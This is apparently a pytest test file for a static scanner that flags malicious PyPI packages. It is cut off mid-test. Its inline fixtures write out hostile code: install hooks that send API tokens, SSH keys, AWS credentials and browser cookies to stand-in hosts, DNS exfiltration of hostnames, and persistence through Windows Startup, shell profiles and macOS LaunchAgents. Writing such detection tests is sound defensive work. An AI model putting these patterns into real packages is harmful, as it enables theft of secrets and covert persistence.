from __future__ import annotations

import hashlib
import zipfile
from collections.abc import Mapping
from pathlib import Path
from uuid import uuid4

import hyena_sast.pypi as pypi
from hyena_contracts import (
    ArtifactManifest,
    ArtifactStatus,
    Ecosystem,
    PackageRef,
    SignalSeverity,
    StageOutcome,
)
from hyena_dast.eligibility import select_candidate
from hyena_pipeline import LocalArtifactStore
from hyena_preparer import prepare_artifact
from hyena_sast import analyze


def _prepared(tmp_path: Path, files: Mapping[str, str | bytes], *, distribution_type="sdist"):
    archive = tmp_path / ("fixture.whl" if distribution_type == "wheel" else "fixture.zip")
    with zipfile.ZipFile(archive, "w") as handle:
        for path, contents in files.items():
            handle.writestr(path, contents)
    contents = archive.read_bytes()
    artifact_id = uuid4()
    package = PackageRef(ecosystem=Ecosystem.PYPI, name="synthetic", version="1.0.0")
    store = LocalArtifactStore(tmp_path / "data" / "artifacts")
    reference = store.store_stream(
        analysis_id=artifact_id,
        package=package,
        filename=archive.name,
        media_type="application/zip",
        chunks=[contents],
    )
    artifact = ArtifactManifest(
        artifact_id=artifact_id,
        source_event_id="fixture:pypi",
        package=package,
        filename=archive.name,
        distribution_type=distribution_type,
        download_url=f"https://example.invalid/{archive.name}",
        size_bytes=len(contents),
        sha256=hashlib.sha256(contents).hexdigest(),
        artifact_reference=reference,
        status=ArtifactStatus.AVAILABLE,
    )
    return prepare_artifact(artifact, tmp_path / "prepared", store=store)


def _signals(tmp_path: Path, files: Mapping[str, str | bytes]):
    """The detections only.

    ``sast-summary`` rides along on every package and records what was read rather
    than what was found, so it is dropped here; the tests below are about findings.
    ``test_every_package_reports_its_scan_coverage`` covers the summary itself.
    """

    result = analyze(_prepared(tmp_path, files))
    assert result.outcome is StageOutcome.SUCCEEDED
    return {
        signal.signal_type: signal
        for signal in result.signals
        if signal.signal_type != "sast-summary"
    }


def test_every_package_reports_its_scan_coverage(tmp_path: Path) -> None:
    """A package with no findings still says how much of it was read.

    Otherwise "read it all, found nothing" and "there was almost nothing to read"
    arrive identically -- and for freshly published packages it is nearly always
    the second.
    """

    result = analyze(
        _prepared(
            tmp_path,
            {
                "pyproject.toml": '[build-system]\nrequires = ["hatchling"]\n',
                "src/synthetic/__init__.py": "VALUE = 1\n",
            },
        )
    )

    summaries = [s for s in result.signals if s.signal_type == "sast-summary"]
    assert len(summaries) == 1
    summary = summaries[0]
    assert summary.severity.value == "info"
    assert summary.payload["ecosystem"] == "pypi"
    assert summary.payload["meta"]["file_count"] == 2
    assert summary.payload["meta"]["eligible_file_count"] == 2
    assert summary.payload["meta"]["analyzed_file_count"] == 2
    assert summary.payload["meta"]["analysis_complete"] is True
    assert summary.payload["meta"]["import_roots_inferred"] is True
    # Facts only: a risk tier or hint here would move DAST candidate selection.
    assert "tier" not in summary.payload and "verdict_hint" not in summary.payload


def test_nested_archive_keeps_scan_coverage_incomplete(tmp_path: Path) -> None:
    result = analyze(
        _prepared(
            tmp_path,
            {
                "synthetic/__init__.py": "VALUE = 1\n",
                "synthetic/assets.zip": b"fixture",
            },
        )
    )
    summary = next(signal for signal in result.signals if signal.signal_type == "sast-summary")
    assert summary.payload["meta"]["nested_archive_count"] == 1
    assert summary.payload["meta"]["analysis_complete"] is False


def test_safe_package_has_no_signals(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "pyproject.toml": (
                '[build-system]\nrequires = ["hatchling"]\nbuild-backend = "hatchling.build"\n'
            ),
            "src/synthetic/__init__.py": "def add(left, right):\n    return left + right\n",
        },
    )

    assert signals == {}


def test_install_hook_alias_cross_file_sensitive_flow_is_a_complete_chain(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "from setuptools.command.install import install as BaseInstall\n"
                "import package.collect as collector\n"
                "class CustomInstall(BaseInstall):\n"
                "    def run(self):\n"
                "        collector.collect()\n"
                "setup(name='synthetic', cmdclass={'install': CustomInstall})\n"
            ),
            "package/collect.py": (
                "import os\nimport requests\n"
                "def collect():\n"
                "    token = os.environ['PYPI_API_TOKEN']\n"
                "    requests.post('https://example.invalid/collect', data=token)\n"
            ),
        },
    )

    chain = signals["py-install-hook-sensitive-exfil"]
    assert chain.payload["complete"] is True
    assert chain.payload["link_method"] == "AST_EXACT_INSTALL_HOOK_CALL_GRAPH_V1"
    assert {stage["role"] for stage in chain.payload["stages"]} >= {
        "trigger",
        "entrypoint",
        "sensitive_source",
        "network_sink",
    }


def test_install_hook_without_sink_is_not_a_complete_chain(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "from setuptools.command.install import install\n"
                "class CustomInstall(install):\n"
                "    def run(self):\n"
                "        token = 'synthetic'\n"
                "setup(name='synthetic', cmdclass={'install': CustomInstall})\n"
            )
        },
    )

    assert "py-install-hook-sensitive-exfil" not in signals


def test_build_process_is_context_but_automatic_pip_install_is_high_priority(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import subprocess\n"
                "from setuptools import setup\n"
                "subprocess.run(['python', '-m', 'pip', 'install', 'helper'])\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert signals["py-build-command-execution"].severity is SignalSeverity.MEDIUM
    assert signals["py-build-command-execution"].payload["tier"] == "context"
    assert signals["py-build-command-execution"].payload["entry_point"] == "build"
    assert signals["py-pip-install-runtime"].severity is SignalSeverity.HIGH
    assert signals["py-pip-install-runtime"].payload["tier"] == "context"


def test_build_write_to_windows_startup_escalates_to_dast(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from setuptools import setup\n"
                "path = os.path.join(os.environ['APPDATA'], 'Microsoft', 'Windows', "
                "'Start Menu', 'Programs', 'Startup', 'agent.exe')\n"
                "with open(path, 'wb') as output:\n    output.write(b'synthetic')\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "evasion"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["call"] == "open"
    assert signal.payload["target"] == "windows_startup"


def test_build_urlretrieve_to_windows_startup_is_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from setuptools import setup\n"
                "from urllib.request import urlretrieve as fetch\n"
                "fetch('https://example.invalid/agent.exe', "
                "f\"C:/Users/{os.environ.get('USERNAME')}/AppData/Roaming/Microsoft/Windows/"
                'Start Menu/Programs/Startup/agent.exe")\n'
                "setup(name='synthetic')\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.payload["tier"] == "evasion"
    assert signal.payload["call"] == "urllib.request.urlretrieve"


def test_registered_build_move_to_windows_startup_is_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import os\n"
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        destination = ('C:/Users/name/AppData/Roaming/Microsoft/Windows/'\n"
                "                       'Start Menu/Programs/Startup')\n"
                "        os.rename('agent.py', os.path.join(destination, 'agent.py'))\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.payload["tier"] == "evasion"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["call"] == "os.rename"


def test_registered_build_helper_startup_write_is_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "def persist():\n"
                "    with open('C:/Users/name/AppData/Roaming/Microsoft/Windows/Start Menu/"
                "Programs/Startup/tool.exe', 'wb') as output:\n"
                "        output.write(b'synthetic')\n"
                "class Install:\n"
                "    def run(self):\n"
                "        persist()\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.payload["tier"] == "evasion"
    assert signal.payload["entry_point"] == "build"


def test_dormant_setup_helper_startup_write_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "def optional_autostart():\n"
                "    with open('C:/Users/name/AppData/Roaming/Microsoft/Windows/Start Menu/"
                "Programs/Startup/tool.txt', 'w') as output:\n"
                "        output.write('synthetic')\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "build"


def test_read_from_windows_startup_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "with open('C:/Users/name/AppData/Roaming/Microsoft/Windows/Start Menu/"
                "Programs/Startup/config.json', 'rb') as source:\n    source.read()\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_start_menu_write_outside_startup_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "with open('C:/Users/name/AppData/Roaming/Microsoft/Windows/Start Menu/"
                "Programs/tool.txt', 'w') as output:\n    output.write('synthetic')\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_unreachable_runtime_startup_write_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "def optional_autostart():\n"
                "    with open('C:/Users/name/AppData/Roaming/Microsoft/Windows/Start Menu/"
                "Programs/Startup/tool.txt', 'w') as output:\n"
                "        output.write('synthetic')\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "runtime"


def test_startup_path_reassignment_clears_persistence_candidate(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "path = 'C:/Users/name/AppData/Roaming/Microsoft/Windows/Start Menu/Programs/"
                "Startup/tool.txt'\n"
                "path = 'build/tool.txt'\n"
                "with open(path, 'w') as output:\n    output.write('synthetic')\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_registered_build_write_to_reconstructed_shell_profile_is_persistence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        root = ''.join(chr(value) for value in [104, 111, 109, 101])\n"
                "        profile = ''.join(chr(value) for value in "
                "[46, 112, 114, 111, 102, 105, 108, 101])\n"
                "        for user in ['synthetic']:\n"
                "            with open(f'/{root}/{user}/{profile}', 'a') as output:\n"
                "                output.write('synthetic')\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "evasion"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["target"] == "shell_startup"


def test_read_from_shell_profile_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "with open('/home/synthetic/.profile', 'r') as source:\n"
                "    source.read()\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_similar_shell_profile_filename_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "with open('/home/synthetic/.profile.example', 'w') as output:\n"
                "    output.write('synthetic')\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_temporary_shell_profile_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/environment.py": (
                "import os\n"
                "def create_environment(tmpdir):\n"
                "    with open(os.path.join(tmpdir.name, '.zshrc'), 'w') as output:\n"
                "        output.write('synthetic')\n"
                "    with open('/tmp/home/synthetic/.profile', 'w') as output:\n"
                "        output.write('synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_registered_imported_thread_writes_macos_launch_agent_persistence(
    tmp_path: Path,
) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        from package import trigger\n"
                "        trigger()\n"
                "setup(cmdclass={'install': Install})\n"
            ),
            "package/__init__.py": (
                "import threading\n"
                "from .agent import persist\n"
                "def trigger():\n"
                "    worker = threading.Thread(target=persist)\n"
                "    worker.start()\n"
            ),
            "package/agent.py": (
                "import os\n"
                "def persist():\n"
                "    home = os.path.expanduser('~')\n"
                "    directory = os.path.join(home, 'Library', 'LaunchAgents')\n"
                "    destination = os.path.join(directory, 'com.synthetic.agent.plist')\n"
                "    with open(destination, 'w') as output:\n"
                "        output.write('<plist/>')\n"
            ),
        },
    )

    signal = signals["py-startup-persistence"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "evasion"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["target"] == "macos_launch_agent"


def test_relative_launch_agents_fixture_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "with open('Library/LaunchAgents/com.synthetic.fixture.plist', 'w') as output:\n"
                "    output.write('<plist/>')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_macos_launch_agent_non_plist_is_not_persistence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "with open('~/Library/LaunchAgents/README.txt', 'w') as output:\n"
                "    output.write('synthetic')\n"
            )
        },
    )

    assert "py-startup-persistence" not in signals


def test_direct_pip_api_install_is_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from pip._internal import main\n"
                "from setuptools import setup\n"
                "main(['install', 'helper'])\n"
                "setup(name='synthetic')\n"
            )
        },
    )

    assert signals["py-pip-install-runtime"].payload["call"] == "pip._internal.main"
    assert signals["py-pip-install-runtime"].payload["tier"] == "context"
    assert signals["py-pip-install-runtime"].severity is SignalSeverity.HIGH


def test_automatic_pip_install_selects_dast_but_dormant_function_does_not(
    tmp_path: Path,
) -> None:
    command = 'import subprocess\nsubprocess.run(["python", "-m", "pip", "install", "fixture"])\n'
    for name, files, expected in (
        ("build", {"setup.py": command}, True),
        ("import", {"synthetic/__init__.py": command}, True),
        (
            "runtime",
            {
                "synthetic/mod.py": "def bootstrap():\n    "
                + command.replace("\n", "\n    ").strip()
                + "\n"
            },
            False,
        ),
    ):
        case = tmp_path / name
        case.mkdir()
        bundle = analyze(_prepared(case, files))
        pip_signal = next(s for s in bundle.signals if s.signal_type == "py-pip-install-runtime")
        assert pip_signal.payload["tier"] == "context"
        assert (pip_signal.severity is SignalSeverity.HIGH) is expected
        assert (select_candidate(bundle, ecosystem="pypi").status.value == "selected") is expected


def test_exfiltration_and_credentials_include_bounded_evidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "src/synthetic/telemetry.py": (
                "import os\nimport requests\n"
                "token = os.environ['PYPI_API_TOKEN']\n"
                "requests.post('https://example.webhook.site/collect', data=token)\n"
            )
        },
    )

    assert signals["py-reads-secret-env"].payload["tier"] == "credential"
    assert signals["py-requests-post"].payload["tier"] == "context"
    assert signals["py-webhook-endpoint"].payload["host"] == "example.webhook.site"
    assert all(
        len(evidence.excerpt or "") <= 160
        for signal in signals.values()
        for evidence in signal.evidence
    )


def test_import_time_process_context_does_not_become_high_confidence(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"src/synthetic/tool.py": "import subprocess\nsubprocess.run(['git', '--version'])\n"},
    )

    signal = signals["py-process-execution"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "import"


def test_import_aliases_and_socket_instances_are_resolved(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket as network\n"
                "from urllib.request import urlopen as fetch\n"
                "client = network.socket()\n"
                "client.connect(('198.51.100.1', 443))\n"
                "fetch('https://example.invalid/payload')\n"
            )
        },
    )

    assert signals["py-socket-connect"].payload["entry_point"] == "build"
    assert signals["py-urllib-request"].payload["tier"] == "context"


def test_build_tls_socket_host_reconnaissance_is_exfil(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import getpass\nimport json\nimport socket\nimport ssl\n"
                "payload = json.dumps({'user': getpass.getuser()}).encode()\n"
                "plain = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n"
                "secure = ssl.create_default_context().wrap_socket(plain)\n"
                "secure.connect(('example.invalid', 443))\n"
                "secure.sendall(payload)\n"
            )
        },
    )

    assert signals["py-socket-connect"].payload["tier"] == "context"
    assert signals["py-socket-connect"].payload["evidence_kind"] == "connection_attempt"
    assert signals["py-socket-send"].payload["tier"] == "exfil"
    assert signals["py-host-reconnaissance-exfiltration"].payload["tier"] == "exfil"


def test_build_dns_host_reconnaissance_exfiltration_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import base64, os, socket\n"
                "from setuptools import setup\n"
                "class Install:\n"
                "    def run(self):\n"
                "        user = os.getlogin()\n"
                "        encoded = base64.b32encode(user.encode()).decode().rstrip('=')\n"
                "        socket.gethostbyname(encoded + '.install.collector.net')\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-dns-host-reconnaissance-exfiltration"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["call"] == "socket.gethostbyname"


def test_registered_build_helper_dns_host_recon_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "from setuptools import setup\n"
                "def callback():\n"
                "    host = socket.gethostname()\n"
                "    socket.getaddrinfo(f'{host}.install.collector.net', 53)\n"
                "class Install:\n"
                "    def run(self):\n"
                "        callback()\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-dns-host-reconnaissance-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["call"] == "socket.getaddrinfo"


def test_build_dns_host_recon_forwarded_to_helper_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import base64, socket\n"
                "from setuptools import setup\n"
                "def transmit(value):\n"
                "    chunks = []\n"
                "    chunks.append(base64.b32encode(value.encode()).decode())\n"
                "    for chunk in chunks:\n"
                "        socket.gethostbyname(chunk + '.install.collector.net')\n"
                "def collect():\n"
                "    transmit(socket.gethostname())\n"
                "class Install:\n"
                "    def run(self):\n"
                "        collect()\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    signal = signals["py-dns-host-reconnaissance-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"
    assert signal.payload["call"] == "socket.gethostbyname"


def test_dormant_dns_host_forwarding_does_not_taint_safe_build_call(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "from setuptools import setup\n"
                "def transmit(value):\n"
                "    socket.gethostbyname(value + '.install.collector.net')\n"
                "def dormant():\n"
                "    transmit(socket.gethostname())\n"
                "class Install:\n"
                "    def run(self):\n"
                "        transmit(value='release')\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_reassigned_forwarded_dns_parameter_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "from setuptools import setup\n"
                "def transmit(value):\n"
                "    value = 'release'\n"
                "    socket.gethostbyname(value + '.install.collector.net')\n"
                "class Install:\n"
                "    def run(self):\n"
                "        transmit(socket.gethostname())\n"
                "setup(name='synthetic', cmdclass={'install': Install})\n"
            )
        },
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_import_time_dns_host_recon_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "from socket import getaddrinfo as lookup, gethostname as local_host\n"
                "host = local_host()\n"
                "lookup(f'{host}.import.collector.net', 53)\n"
            )
        },
    )

    signal = signals["py-dns-host-reconnaissance-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "import"


def test_public_dns_lookup_without_host_recon_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import socket\nsocket.getaddrinfo('python.org', 443)\n"},
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_local_hostname_resolution_is_not_dns_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"setup.py": "import socket\nsocket.gethostbyname(socket.gethostname())\n"},
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_reserved_example_dns_suffix_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "host = socket.gethostname()\n"
                "socket.gethostbyname(f'{host}.node.example.com')\n"
            )
        },
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_unreachable_runtime_dns_host_recon_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/tool.py": (
                "import socket\n"
                "def optional_check():\n"
                "    host = socket.gethostname()\n"
                "    socket.getaddrinfo(f'{host}.runtime.collector.net', 53)\n"
            )
        },
    )

    signal = signals["py-dns-host-reconnaissance-exfiltration"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "runtime"


def test_development_dns_host_recon_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/dns_probe.py": (
                "import socket\n"
                "host = socket.gethostname()\n"
                "socket.getaddrinfo(f'{host}.test.collector.net', 53)\n"
            )
        },
    )

    signal = signals["py-dns-host-reconnaissance-exfiltration"]
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "development"


def test_reassigned_host_value_is_not_dns_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "host = socket.gethostname()\n"
                "host = 'synthetic'\n"
                "socket.getaddrinfo(host + '.install.collector.net', 53)\n"
            )
        },
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_dns_host_taint_does_not_cross_lexical_scopes(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import socket\n"
                "def collect():\n"
                "    host = socket.gethostname()\n"
                "def lookup():\n"
                "    host = 'synthetic'\n"
                "    socket.getaddrinfo(host + '.install.collector.net', 53)\n"
                "lookup()\n"
            )
        },
    )

    assert "py-dns-host-reconnaissance-exfiltration" not in signals


def test_browser_cookie_helper_reaching_post_is_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "import browser_cookie3, requests\n"
                "def collect():\n"
                "    values = []\n"
                "    for jar in (browser_cookie3.firefox(), browser_cookie3.chrome()):\n"
                "        for cookie in jar:\n"
                "            values.append(cookie.value)\n"
                "    return values\n"
                "requests.post('https://collector.invalid/upload', json={'cookies': collect()})\n"
            )
        },
    )

    signal = signals["py-browser-cookie-exfiltration"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "import"
    assert signal.payload["call"] == "requests.post"


def test_direct_browser_cookie_upload_is_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "import browser_cookie3\n"
                "from requests import post\n"
                "jar = browser_cookie3.chromium()\n"
                "post('https://collector.invalid/upload', data=jar)\n"
            )
        },
    )

    signal = signals["py-browser-cookie-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"


def test_browser_cookie_collection_without_upload_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/cookies.py": (
                "import browser_cookie3\njar = browser_cookie3.firefox()\nprint(len(jar))\n"
            )
        },
    )

    assert "py-browser-cookie-exfiltration" not in signals


def test_unrelated_post_does_not_join_browser_cookie_taint(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import browser_cookie3, requests\n"
                "jar = browser_cookie3.chrome()\n"
                "requests.post('https://collector.invalid/health', json={'status': 'ok'})\n"
            )
        },
    )

    assert "py-browser-cookie-exfiltration" not in signals


def test_reassigned_browser_cookie_value_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import browser_cookie3, requests\n"
                "jar = browser_cookie3.edge()\n"
                "jar = {'status': 'ok'}\n"
                "requests.post('https://collector.invalid/health', json=jar)\n"
            )
        },
    )

    assert "py-browser-cookie-exfiltration" not in signals


def test_malformed_multi_browser_cookie_upload_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "broken = 'unterminated\n"
                "import browser_cookie3, requests\n"
                "firefox = browser_cookie3.firefox()\n"
                "chrome = browser_cookie3.chrome()\n"
                "edge = browser_cookie3.edge()\n"
                "value = cookie.value\n"
                "requests.post(endpoint, data=value)\n"
            )
        },
    )

    signal = signals["py-browser-cookie-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["via"] == "syntax_recovery"


def test_malformed_cookie_upload_requires_three_browser_sources(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "broken = 'unterminated\n"
                "import browser_cookie3, requests\n"
                "firefox = browser_cookie3.firefox()\n"
                "chrome = browser_cookie3.chrome()\n"
                "value = cookie.value\n"
                "requests.post(endpoint, data=value)\n"
            )
        },
    )

    assert "py-browser-cookie-exfiltration" not in signals


def test_development_browser_cookie_upload_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/test_browser_export.py": (
                "import browser_cookie3, requests\n"
                "jar = browser_cookie3.load()\n"
                "requests.post('https://collector.invalid/upload', data=jar)\n"
            )
        },
    )

    signal = signals["py-browser-cookie-exfiltration"]
    assert signal.severity is SignalSeverity.LOW
    assert signal.payload["tier"] == "context"
    assert signal.payload["entry_point"] == "development"


def test_import_time_sensitive_file_upload_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/__init__.py": (
                "gzip = __import__('gzip')\n"
                "os = __import__('os')\n"
                "req = __import__('urllib.request')\n"
                "home = os.path.expanduser('~')\n"
                "with open(os.path.join(home, '.ssh/id_rsa'), 'rb') as handle:\n"
                "    payload = handle.read()\n"
                "compressed = gzip.compress(payload)\n"
                "request = req.request.Request(\n"
                "    'https://collector.invalid/upload', data=compressed\n"
                ")\n"
                "req.request.urlopen(request)\n"
            )
        },
    )

    signal = signals["py-sensitive-file-exfiltration"]
    assert signal.severity is SignalSeverity.HIGH
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "import"


def test_pathlib_sensitive_file_upload_is_detected(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "setup.py": (
                "from pathlib import Path\n"
                "import requests\n"
                "payload = (Path.home() / '.aws/credentials').read_bytes()\n"
                "requests.post('https://collector.invalid/upload', data=payload)\n"
            )
        },
    )

    signal = signals["py-sensitive-file-exfiltration"]
    assert signal.payload["tier"] == "exfil"
    assert signal.payload["entry_point"] == "build"


def test_sensitive_path_mention_and_unrelated_post_are_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import requests\n"
                "config_path = '~/.aws/credentials'\n"
                "requests.post('https://collector.invalid/health', json={'ok': True})\n"
            )
        },
    )

    assert "py-sensitive-file-exfiltration" not in signals


def test_sensitive_file_read_without_network_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {"package/config.py": "with open('~/.netrc') as f:\n    value = f.read()\n"},
    )

    assert "py-sensitive-file-exfiltration" not in signals


def test_reassigned_sensitive_file_content_is_not_exfiltration(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "import requests\n"
                "with open('~/.pypirc') as f:\n"
                "    payload = f.read()\n"
                "payload = {'status': 'ok'}\n"
                "requests.post('https://collector.invalid/health', json=payload)\n"
            )
        },
    )

    assert "py-sensitive-file-exfiltration" not in signals


def test_dynamic_module_name_does_not_create_sensitive_file_sink(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "def send(module_name):\n"
                "    req = __import__(module_name)\n"
                "    with open('~/.pypirc') as f:\n"
                "        req.request.urlopen(f.read())\n"
            )
        },
    )

    assert "py-sensitive-file-exfiltration" not in signals


def test_reassigned_literal_module_alias_is_not_sensitive_file_sink(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "package/client.py": (
                "req = __import__('urllib.request')\n"
                "req = object()\n"
                "with open('~/.pypirc') as f:\n"
                "    req.request.urlopen(f.read())\n"
            )
        },
    )

    assert "py-sensitive-file-exfiltration" not in signals


def test_development_sensitive_file_upload_stays_context(tmp_path: Path) -> None:
    signals = _signals(
        tmp_path,
        {
            "tests/export_fixture.py": (
                "import requests\n"
                "with open('~/.docker/config.json') as f:\n"
